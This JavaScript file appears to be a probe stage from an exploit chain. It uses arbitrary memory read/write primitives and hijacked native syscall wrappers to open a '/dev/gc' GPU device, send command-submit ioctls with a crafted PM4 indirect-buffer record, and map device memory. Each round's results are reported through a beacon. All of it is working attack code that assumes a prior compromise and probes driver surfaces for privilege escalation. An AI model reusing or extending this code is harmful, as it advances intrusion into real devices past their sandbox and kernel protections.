// probe285 — GC submit path (audit plan P0 + P1 + P2).
// R0: open("/dev/gc", O_RDWR)
// R1: P0  ioctl(gc, 0xc0108102, {flags=0,num_ibs=0,ib_va=0})  -> expect 0
// R2: P1  mmap offsets 0/0x1000/0x2000/0x3000 (0x4000 each), read first dword
// R3: P2  ioctl(gc, 0xc0108102, {0,1,ib_rec}) where ib_rec =
//         {0xc0023300, ib_page_lo, ib_page_hi, 5} and ib_page is 0x1000 of
//         type-0 NOPs (zeros). One NOP IB committed to the ring.
// Risky submit is LAST: P0/P1 results are beaconed per-round before it.
globalThis.POC_ROUNDS = 4;
globalThis.POC_QUIET = false;

const P285_IOCTL_SUBMIT = 0xc0108102;
const P285_OFFSETS = [0, 0x1000, 0x2000, 0x3000];

let P285_path = 0, P285_p0 = 0, P285_submit = 0, P285_ib_rec = 0, P285_ib_page = 0;
let P285_fd = -1;
let P285_maps = [-1, -1, -1, -1];
let P285_p0_ret = -2, P285_p0_err = -2;
let P285_p2_ret = -2, P285_p2_err = -2;

function P285_str(text) {
  const p = malloc(text.length + 1);
  for (let i = 0; i < text.length; i++) write8(p + i, text.charCodeAt(i) & 0xff);
  write8(p + text.length, 0);
  return p;
}
function P285_prev(i) {
  const v = globalThis.POC_PREV;
  if (!v || v[i] === null || v[i] === undefined) return null;
  return BigInt.asIntN(64, v[i]);
}
function P285_err(ptrBig) {
  if (ptrBig === null || ptrBig <= 0n || ptrBig > BigInt(Number.MAX_SAFE_INTEGER)) return -1;
  try { return read_uint32(read_memory(Number(ptrBig), 4, 'P285_E'), 0); } catch (e) { return -3; }
}
function poc_prepare() {
  P285_path = P285_str('/dev/gc');
  P285_p0 = malloc(0x10);
  for (let i = 0; i < 0x10; i++) write8(P285_p0 + i, 0);

  // IB contents: 0x1000 bytes of 0x00 (type-0 NOP padding).
  P285_ib_page = malloc(0x1000);
  for (let i = 0; i < 0x1000; i++) write8(P285_ib_page + i, 0);

  // 16-byte PM4 INDIRECT_BUFFER record, driver template.
  P285_ib_rec = malloc(0x10);
  const b = BigInt(P285_ib_page);
  write32(P285_ib_rec + 0, 0xc0023300);
  write32(P285_ib_rec + 4, b & 0xffffffffn);
  write32(P285_ib_rec + 8, (b >> 32n) & 0xffffffffn);
  write32(P285_ib_rec + 12, 5);

  // Submit struct {flags, num_ibs, ib_array_va}.
  P285_submit = malloc(0x10);
  write32(P285_submit + 0, 0);
  write32(P285_submit + 4, 1);
  write64(P285_submit + 8, BigInt(P285_ib_rec));

  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets;
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    return [
      { rax: 5, address: t.syscall_wrapper, args: [P285_path, 2], tag: 'open' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 1) {
    return [
      { rax: 54, address: t.syscall_wrapper, args: [P285_fd, P285_IOCTL_SUBMIT, P285_p0], tag: 'p0' },
      { address: t.errno_fn, args: [], tag: 'errno' },
    ];
  }
  if (round === 2) {
    const calls = [];
    for (let i = 0; i < P285_OFFSETS.length; i++) {
      calls.push({ rax: 477, address: t.syscall_wrapper, args: [0, 0x4000, 3, 1, P285_fd, P285_OFFSETS[i]], tag: 'map' + i });
    }
    calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return calls;
  }
  return [
    { rax: 54, address: t.syscall_wrapper, args: [P285_fd, P285_IOCTL_SUBMIT, P285_submit], tag: 'p2' },
    { address: t.errno_fn, args: [], tag: 'errno' },
  ];
}
function poc_done() {
  const round = globalThis.POC_ROUND;
  if (round === 0) {
    const v = P285_prev(1);
    P285_fd = v === null ? -1 : Number(v);
  }
  if (round === 1) {
    P285_p0_ret = P285_prev(1) === null ? -2 : Number(P285_prev(1));
    P285_p0_err = P285_err(P285_prev(2));
  }
  if (round === 2) {
    for (let i = 0; i < P285_OFFSETS.length; i++) {
      const v = P285_prev(1 + i);
      P285_maps[i] = v === null ? -1 : Number(v);
    }
  }
  if (round === 3) {
    P285_p2_ret = P285_prev(1) === null ? -2 : Number(P285_prev(1));
    P285_p2_err = P285_err(P285_prev(2));
  }
  return round + 1 >= 4;
}
function poc_finish() {
  let maps = '';
  for (let i = 0; i < P285_OFFSETS.length; i++) {
    let head = 'x';
    try {
      if (P285_maps[i] > 0) {
        const w = read_uint32(read_memory(P285_maps[i], 4, 'P285_B'), 0) >>> 0;
        head = ('0000000' + w.toString(16)).slice(-8);
      }
    } catch (e) { head = 'err'; }
    maps += `m${i}=0x${P285_maps[i].toString(16)}:${head} `;
  }
  beacon('P285', `fd=${P285_fd}|p0=${P285_p0_ret}/e${P285_p0_err}|p2=${P285_p2_ret}/e${P285_p2_err}|ib=0x${P285_ib_page.toString(16)}|${maps}`);
}
